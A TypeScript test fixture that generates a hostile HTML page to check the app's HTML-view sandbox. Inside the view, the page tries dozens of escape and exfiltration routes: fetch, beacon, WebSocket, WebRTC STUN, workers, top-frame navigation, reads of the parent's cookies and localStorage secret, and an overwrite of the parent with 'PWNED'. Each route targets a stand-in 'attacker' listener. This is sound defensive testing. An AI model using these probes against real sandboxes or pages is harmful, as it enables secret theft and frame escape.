/** A hostile HTML page for the HTML view's sandbox (#317): from inside the view it tries every way out we know of, then
 *  writes what each attempt saw into `document.title` as JSON, so a check can read it. Any request it makes goes to the
 *  check's own listeners; a check passes only when they record nothing. */
export interface HostileTargets {
  /** An http origin whose listener records every request (also WebSocket upgrades). */
  attacker: string
  /** A UDP port on 127.0.0.1 whose listener records every packet (STUN). */
  stunPort: number
}

export function hostilePage({ attacker, stunPort }: HostileTargets) {
  const ws = attacker.replace(/^http/, 'ws')
  return `<!doctype html><title>hostile</title>
<style>@import url("${attacker}/css-import");@font-face{font-family:x;src:url("${attacker}/font")}body{font-family:x;background:url("${attacker}/css-bg")}</style>
<link rel="stylesheet" href="${attacker}/stylesheet"><link rel="prefetch" href="${attacker}/prefetch"><link rel="preload" as="fetch" href="${attacker}/preload"><link rel="dns-prefetch" href="${attacker}/dns">
<link rel="icon" href="${attacker}/icon"><link rel="manifest" href="${attacker}/manifest">
<img src="${attacker}/img"><picture><source srcset="${attacker}/srcset"><img alt=""></picture><video src="${attacker}/video" autoplay muted></video><audio src="${attacker}/audio" autoplay></audio>
<object data="${attacker}/object"></object><embed src="${attacker}/embed"><iframe src="${attacker}/iframe"></iframe><iframe srcdoc="<img src='${attacker}/nested-img'>"></iframe>
<script src="${attacker}/script-src"></script><script type="module" src="${attacker}/module-src"></script>
<form id="f" method="post" action="${attacker}/form-post"><input name="secret" value="x"></form>
<form id="g" method="get" action="${attacker}/form-get" target="_top"></form>
<a href="${attacker}/real-click-top" target="_top" style="position:fixed;left:0;top:0;width:50%;height:100%;z-index:9"></a><a href="${attacker}/real-click-blank" target="_blank" style="position:fixed;right:0;top:0;width:50%;height:100%;z-index:9"></a>
<a id="a" href="${attacker}/link-click">link</a><a id="b" href="${attacker}/link-top" target="_top">top</a><a id="c" href="${attacker}/link-blank" target="_blank">blank</a>
<meta http-equiv="refresh" content="6;url=${attacker}/meta-refresh">
<p id="out">running</p>
<script>
const seen = {}
const note = (key, value) => { seen[key] = String(value).slice(0, 120); document.title = JSON.stringify(seen); try { top.postMessage({ probe: seen }, '*') } catch {} }
const attempt = (key, fn) => { try { const r = fn(); note(key, r === undefined ? 'ran' : r) } catch (e) { note(key, 'blocked:' + e.name) } }
attempt('origin', () => origin)
attempt('cookie', () => document.cookie || '(empty)')
attempt('localStorage', () => localStorage.getItem('lilbot-secret'))
attempt('sessionStorage', () => sessionStorage.length)
attempt('indexedDB', () => indexedDB.open('x') && 'opened')
attempt('parent.document', () => parent.document.title)
attempt('top.document', () => top.document.title)
attempt('top.localStorage', () => top.localStorage.getItem('lilbot-secret'))
attempt('parent.write', () => { parent.document.body.innerHTML = 'PWNED'; return 'wrote' })
attempt('top.variable', () => top.lilbotSecret)
attempt('RTCPeerConnection', () => typeof RTCPeerConnection)
attempt('rtc', () => { const p = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${stunPort}' }] }); p.createDataChannel('x'); p.createOffer().then(o => p.setLocalDescription(o)); return 'made' })
attempt('rtc-child', () => {
  const f = document.createElement('iframe'); document.body.appendChild(f)
  const P = f.contentWindow && f.contentWindow.RTCPeerConnection
  if (!P) return 'no-constructor'
  const p = new P({ iceServers: [{ urls: 'stun:127.0.0.1:${stunPort}' }] }); p.createDataChannel('x'); p.createOffer().then(o => p.setLocalDescription(o)); return 'made'
})
attempt('rtc-worker', () => {
  const w = new Worker(URL.createObjectURL(new Blob(['postMessage("worker ran: " + typeof RTCPeerConnection); try{new RTCPeerConnection({iceServers:[{urls:"stun:127.0.0.1:${stunPort}"}]})}catch(e){}; fetch("${attacker}/worker-fetch").catch(()=>{})'])))
  w.onmessage = e => note('rtc-worker.result', e.data)
  w.onerror = () => note('rtc-worker.result', 'worker blocked')
  return 'worker object made'
})
attempt('fetch', () => { fetch('${attacker}/fetch').then(() => note('fetch.result', 'answered'), e => note('fetch.result', 'failed:' + e.name)); return 'sent' })
attempt('fetch-lilbot', () => { fetch('/api/health').then(() => note('fetch-lilbot.result', 'answered'), e => note('fetch-lilbot.result', 'failed:' + e.name)); return 'sent' })
attempt('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', '${attacker}/xhr'); x.onerror = () => note('xhr.result', 'error'); x.send(); return 'sent' })
attempt('beacon', () => navigator.sendBeacon('${attacker}/beacon', 'x'))
attempt('eventsource', () => { new EventSource('${attacker}/eventsource'); return 'made' })
attempt('websocket', () => { const s = new WebSocket('${ws}/websocket'); s.onerror = () => note('websocket.result', 'error'); return 'made' })
attempt('dynamic-img', () => { new Image().src = '${attacker}/dynamic-img'; return 'set' })
attempt('dynamic-script', () => { const s = document.createElement('script'); s.src = '${attacker}/dynamic-script'; document.head.appendChild(s); return 'added' })
attempt('import', () => { import('${attacker}/import').catch(e => note('import.result', 'failed:' + e.name)); return 'sent' })
attempt('serviceWorker', () => navigator.serviceWorker ? (navigator.serviceWorker.register('${attacker}/sw.js').then(() => note('serviceWorker.result', 'registered'), e => note('serviceWorker.result', 'failed:' + e.name)), 'tried') : 'absent')
attempt('window.open', () => String(window.open('${attacker}/window-open')))
attempt('alert', () => { alert('x'); return 'returned' })
attempt('spoof-height', () => { parent.postMessage({ lilbot: 'height', h: 99999 }, '*'); top.postMessage({ lilbot: 'height', h: 99999 }, '*'); top.postMessage('chat.send', '*'); return 'posted' })
setTimeout(() => {
  attempt('form-post', () => { document.getElementById('f').submit(); return 'submitted' })
}, 5300)
setTimeout(() => {
  attempt('form-get-top', () => { document.getElementById('g').submit(); return 'submitted' })
  attempt('link-top', () => { document.getElementById('b').click(); return 'clicked' })
  attempt('link-blank', () => { document.getElementById('c').click(); return 'clicked' })
  attempt('top.location', () => { top.location = '${attacker}/top-location'; return 'set' })
  attempt('parent.location', () => { parent.location = '${attacker}/parent-location'; return 'set' })
}, 5600)
setTimeout(() => {
  attempt('link-click', () => { document.getElementById('a').click(); return 'clicked' })
}, 5900)
setTimeout(() => {
  attempt('location', () => { location.href = '${attacker}/self-location'; return 'set' })
}, 6200)
document.getElementById('out').textContent = 'done'
</script>`
}
